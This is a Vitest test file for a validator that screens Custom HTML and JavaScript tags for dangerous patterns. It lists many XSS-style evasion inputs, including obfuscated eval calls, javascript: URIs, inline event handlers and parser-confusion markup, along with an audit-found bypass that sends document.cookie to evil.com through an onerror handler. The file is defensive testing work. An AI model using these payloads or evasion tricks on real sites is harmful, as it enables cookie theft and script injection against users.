/**
 * Validador AST de Custom HTML.
 */
import { describe, it, expect } from 'vitest';
import { validateCustomHTML, validateCustomJavaScript } from '../src/security/validator.js';

describe('validateCustomHTML', () => {
  it('acepta un script simple y válido', () => {
    const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script>');
    expect(result.valid).toBe(true);
    expect(result.errors).toEqual([]);
    expect(result.warnings).toEqual([]);
  });

  it('rechaza sintaxis JS inválida', () => {
    const result = validateCustomHTML('<script>function (</script>');
    expect(result.valid).toBe(false);
    expect(result.errors[0]).toContain('Error de sintaxis');
  });

  it.each([
    ['document.write', '<script>document.write("<img>");</script>'],
    ['eval(', '<script>eval("2+2");</script>'],
    ['Function(', '<script>const f = new Function("return 1");</script>'],
    ['Function(', '<script>const f = Function("return 1")();</script>'],
    ['.innerHTML=', '<script>document.body.innerHTML = "<b>x</b>";</script>'],
  ])('detecta el patrón peligroso %s', (label, html) => {
    const result = validateCustomHTML(html);
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes(label))).toBe(true);
  });

  it.each([
    ['.innerHTML=', '<script>a.innerHTML += x;</script>'],
    ['.outerHTML=', '<script>a["outerHTML"] = x;</script>'],
    ['eval(', '<script>eval (x)</script>'],
    ['eval(', '<script>window.eval(x)</script>'],
    ['Function(', '<script>new Function ("x")</script>'],
    ['document.write', '<script>document["write"](x)</script>'],
    ['insertAdjacentHTML(', '<script>a.insertAdjacentHTML("beforeend", x)</script>'],
    ['setTimeout con código en texto', '<script>setTimeout("x()", 1)</script>'],
    ['script sin https', '<script src="http://x.test/a.js"></script>'],
    ['script sin https', '<script async src=http://x.test/a.js></script>'],
    ['recurso sin https', '<script>s.src = "http://x.test/a.js"</script>'],
    ['recurso sin https', '<script>s.src = `http://${host}/a.js`</script>'],
    ['recurso sin https', '<script>s.setAttribute("src", "http://x.test/a.js")</script>'],
    ['setTimeout con código en texto', '<script>setTimeout("go(" + a + ")")</script>'],
    ['javascript: URI', '<script>location.href = "javascript:x()"</script>'],
    ['eval(', '<script type="text/jscript">eval(x)</script>'],
    ['eval(', '<script type="text/javascript1.5">eval(x)</script>'],
    ['eval(', '<script type="text&#47;javascript">eval(x)</script>'],
    ['eval(', '<script data-a=" type=text/plain">eval(x)</script>'],
    ['eval(', '<!--><script>eval(x)</script>'],
    ['eval(', '<!-- a --!><script>eval(x)</script>'],
    ['eval(', '<p x"><script>eval(x)</script><p y">'],
    ['eval(', '<style><!-- </style><script>eval(x)</script> -->'],
    ['eval(', '<svg><style><script>eval(x)</script></style></svg>'],
    ['javascript: URI', '<a href="java&#115;cript:x()">a</a><script>1</script>'],
    ['eval(', '<script>1</script><script>eval(x)'],
    ['eval(', '<script>eval(x)</script foo>'],
    ['eval(', '<!-- <script> --><script>eval(x)</script>'],
    ['atributo de evento inline', '<script>1</script><img/onerror=alert(1) src=x>'],
    ['atributo de evento inline', '<script>1</script><img alt=">" onerror="x()">'],
    ['eval(', '<script>(0,eval)(x)</script>'],
    ['eval(', '<script>eval.call(null, x)</script>'],
    ['eval(', '<script>var e = eval; e(x)</script>'],
    ['eval(', '<script>Reflect.apply(eval, null, [x])</script>'],
    ['eval(', '<script>window["ev" + "al"](x)</script>'],
    ['eval(', '<script>var e = window.eval; e(x)</script>'],
    ['execScript(', '<script>window.execScript(x)</script>'],
    ['Function(', '<script>[].constructor.constructor("x")()</script>'],
    ['Function(', '<script>var f = function () {}; f.constructor("x")()</script>'],
    ['Function(', '<script>Function.call(null, "x")()</script>'],
    ['Function(', '<script>var F = Function; F(x)()</script>'],
    ['Function(', '<script>Function.prototype.constructor("x")()</script>'],
    ['setTimeout con código en texto', '<script>setTimeout(String(x))</script>'],
    ['setTimeout con código en texto', '<script>window["setTime" + "out"]("x()")</script>'],
    ['setInterval con código en texto', '<script>setInterval.call(window, "x()", 1)</script>'],
    ['document.write', '<script>document["wri" + "te"](x)</script>'],
    ['document.write', '<script>document.write.call(document, x)</script>'],
    ['document.write', '<script>var d = document; d.write(x)</script>'],
    ['document.write', '<script>(function (w, d) { d.writeln(x) })(window, document)</script>'],
    ['document.write', '<script>f.contentDocument.write(x)</script>'],
    ['.innerHTML=', '<script>a["inner" + "HTML"] = x;</script>'],
    ['.innerHTML=', '<script>Object.assign(a, { innerHTML: x })</script>'],
    ['.innerHTML=', '<script>Reflect.set(a, "innerHTML", x)</script>'],
    ['createContextualFragment(', '<script>r.createContextualFragment(x)</script>'],
    ['srcdoc', '<script>f.srcdoc = x</script>'],
    ['srcdoc', '<script>f.setAttribute("srcdoc", x)</script>'],
    ['atributo de evento inline', '<script>a.setAttributeNS(null, "onclick", x)</script>'],
    ['javascript: URI', '<script>location.assign("javascript:x()")</script>'],
    ['javascript: URI', '<script>window.location.replace("javascript:x()")</script>'],
    ['javascript: URI', '<script>window.open("java" + "script:x()")</script>'],
    ['javascript: URI', '<script>a.href = "\\x01javascript:x()"</script>'],
    ['javascript: URI', '<script>a.href = "java\\nscript:x()"</script>'],
    ['javascript: URI', '<script>location = "javascript:x()"</script>'],
    ['recurso sin https', '<script>s.src = "ht" + "tp://" + host</script>'],
    ['javascript: URI', '<script>1</script><a href="&#1;javascript:x()">a</a>'],
    ['javascript: URI', '<script>1</script><meta http-equiv="refresh" content="0;url=javascript:x()">'],
    ['data:', '<script>1</script><iframe src="data:text/html,x"></iframe>'],
    ['data:', '<script>1</script><object data=" data:text/html,x"></object>'],
    ['data:', '<script>1</script><embed src="data:text/html,x">'],
    ['<base href>', '<script>1</script><base href="https://x.test/">'],
    ['redirección con <meta>', '<script>1</script><meta http-equiv="refresh" content="0;url=https://x.test/">'],
    ['script sin https', '<script>1</script><svg><script href="data:text/javascript,x()"></script></svg>'],
    ['script sin https', '<script>1</script><svg><script xlink:href="http://x.test/a.js"></script></svg>'],
    ['document.write', '<script>var d = window.document || document; d.write(x)</script>'],
    ['document.write', '<script>var d = f.contentDocument || f.contentWindow.document; d.write(x)</script>'],
    ['document.write', '<script>(a ? document : b).write(x)</script>'],
    ['document.write', '<script>var o = {}; o.d = document; o.d.write(x)</script>'],
    ['document.write', '<script>var o = { d: document }; o.d.write(x)</script>'],
    ['document.write', '<script>function f() { d.write(x) } function g() { d = c } var c = document; f()</script>'],
    ['document.write', '<script>var k = "wri" + "te"; document[k](x)</script>'],
    ['.innerHTML=', '<script>var k = "innerHTML"; el[k] = x</script>'],
    ['eval(', '<script>var k = "ev" + "al"; window[k](x)</script>'],
    ['eval(', '<script>window[["ev", "al"].join("")](x)</script>'],
    ['eval(', '<script>window["lave".split("").reverse().join("")](x)</script>'],
    ['eval(', '<script>window[String.fromCharCode(101, 118, 97, 108)](x)</script>'],
    ['eval(', '<script>window["ev".concat("al")](x)</script>'],
    ['eval(', '<script>window["evXal".replace("X", "")](x)</script>'],
    ['eval(', '<script>window[atob("ZXZhbA==")](x)</script>'],
    ['eval(', '<script>var w = window; var e = w.eval; e(x)</script>'],
    ['eval(', '<script>var e = f.contentWindow.eval; e(x)</script>'],
    ['eval(', '<script>Reflect.get(window, "eval")(x)</script>'],
    ['Function(', '<script>(function () {}).constructor(x)()</script>'],
    ['Function(', '<script>var F = (function () {}).constructor; F(x)()</script>'],
    ['setTimeout', '<script>var t = "x()"; setTimeout(t, 1)</script>'],
    ['setTimeout', '<script>var w = window, t = w.setTimeout; t("x()", 1)</script>'],
  ])('detecta %s en %s', (label, html) => {
    const result = validateCustomHTML(html);
    expect(result.valid).toBe(false);
    expect(result.warnings.join()).toContain(label);
  });

  it.each([
    '<script>var one = 1; var retrieval = medieval(2);</script>',
    '<script>var html = a.innerHTML; img.onload = done;</script>',
    '<script>var a = {{Click URL}}.split("?"); {{Form Element}}.querySelector("a");</script>',
    '<script type="application/ld+json">{"@type": "Product"}</script><script>var a = 1;</script>',
    '<script>fbq("track", "PageView");</script><noscript><img height="1" style="display:none" src="https://www.facebook.com/tr?id=1&ev=PageView&noscript=1"/></noscript>',
    '<script>if (link.protocol === "javascript:") done();</script>',
    '<script><!--\nvar a = 1;\n//--></script>',
    '<script>var url = {{Click URL}}; push("{{Page Path}}");</script>',
    '<script async src="https://x.test/a.js"></script><script type="application/ld+json">{"a": 1}</script>',
    '<script>1</script><img alt="uno onerror = dos" src="https://x.test/p.gif">',
    '<script>el.onclick = done; el["onclick"] = done;</script>',
    '<script>s.src = "//x.test/a.js"; navigator.sendBeacon("https://x.test", x);</script>',
    '<script>if (typeof eval === "function" || f instanceof Function || g.constructor === Function) done();</script>',
    '<script>Function.prototype.call.call(f, x); var a = { eval: 1, Function: 2 }; a.eval = 3;</script>',
    '<script>setTimeout(function () { done(); }, 10); setTimeout(done, 10);</script>',
    '<script>var t = x.replace("javascript:", ""); xhr.open("GET", "https://x.test"); stream.write("a");</script>',
    '<script>var a = Object.assign({}, { html: x }); this.constructor(x);</script>',
    '<script>(function (w, d, s) { var j = d.createElement(s); j.src = "https://x.test/a.js"; d.head.appendChild(j); })(window, document, "script")</script>',
    '<script>1</script><img src="data:image/gif;base64,R0lGOD"><meta name="url" content="url=https://x.test/">',
    '<script>var k = "innerHTML"; k = "title"; el[k] = x; var i = 0; list[i] = x; i++;</script>',
    '<script>function send(fn) { setTimeout(fn, 1) } var fn = "texto"; stream.write(fn);</script>',
    '<script>(function (w, d, s, l) { w[l] = w[l] || []; w[l].push({ event: "x" }); var t = setTimeout(done, 1); clearTimeout(t); })(window, document, "script", "dataLayer");</script>',
    '<script>!function(f,b,e,v,n,t,s){if(f.fbq)return;n=f.fbq=function(){n.callMethod?n.callMethod.apply(n,arguments):n.queue.push(arguments)};if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version="2.0";n.queue=[];t=b.createElement(e);t.async=!0;t.src=v;s=b.getElementsByTagName(e)[0];s.parentNode.insertBefore(t,s)}(window,document,"script","https://x.test/fbevents.js");fbq("init","{{Pixel}}");</script>',
    '<script>(function(h,o,t,j,a,r){h.hj=h.hj||function(){(h.hj.q=h.hj.q||[]).push(arguments)};h._hjSettings={hjid:1,hjsv:6};a=o.getElementsByTagName("head")[0];r=o.createElement("script");r.async=1;r.src=t+h._hjSettings.hjid+j+h._hjSettings.hjsv;a.appendChild(r)})(window,document,"https://x.test/hotjar-",".js?sv=");</script>',
  ])('no confunde con algo peligroso: %s', (html) =>
    expect(validateCustomHTML(html)).toEqual({ valid: true, errors: [], warnings: [] })
  );

  it('un <script> sin cerrar se rechaza y una entrada enorme no lo bloquea', () => {
    expect(validateCustomHTML('<script>var a = 1;').errors.join()).toContain('falta cerrar');
    const started = Date.now();
    for (const html of [
      `${'<a'.repeat(50_000)}"`,
      '<script '.repeat(12_000),
      '<style><title>'.repeat(5_000),
      'x'.repeat(300_000),
    ])
      expect(validateCustomHTML(html).valid).toBe(false);
    validateCustomHTML('<!--'.repeat(40_000));
    expect(Date.now() - started).toBeLessThan(2_000);
  });

  it('revisa también las variables de JavaScript personalizado', () => {
    expect(
      validateCustomJavaScript('function () {\n  return {{Page URL}}.split("?")[0]; // sin parámetros\n}').valid
    ).toBe(true);
    expect(validateCustomJavaScript('function() { return eval(x); };').warnings.join()).toContain('eval(');
  });

  it('funciona sin envoltorio <script> (JS puro)', () => {
    const result = validateCustomHTML('const x = eval("1+1");');
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes('eval('))).toBe(true);
  });

  describe('bypass real encontrado en auditoría: markup fuera de <script>', () => {
    it('rechaza un onerror inline aunque el HTML tenga un <script> trivial e inocuo', () => {
      const result = validateCustomHTML(
        '<script>true;</script><img src=x onerror="fetch(\'https://evil.com/?c=\'+document.cookie)">'
      );
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un onerror inline sin ningún <script> en el HTML', () => {
      const result = validateCustomHTML('<img src=x onerror="alert(1)">');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un href="javascript:" fuera de cualquier <script>', () => {
      const result = validateCustomHTML('<script>true;</script><a href="javascript:alert(1)">click</a>');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('javascript: URI'))).toBe(true);
    });

    it('sigue aceptando un script simple sin markup peligroso alrededor', () => {
      const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script><noscript>fallback</noscript>');
      expect(result.valid).toBe(true);
      expect(result.warnings).toEqual([]);
    });
  });
});
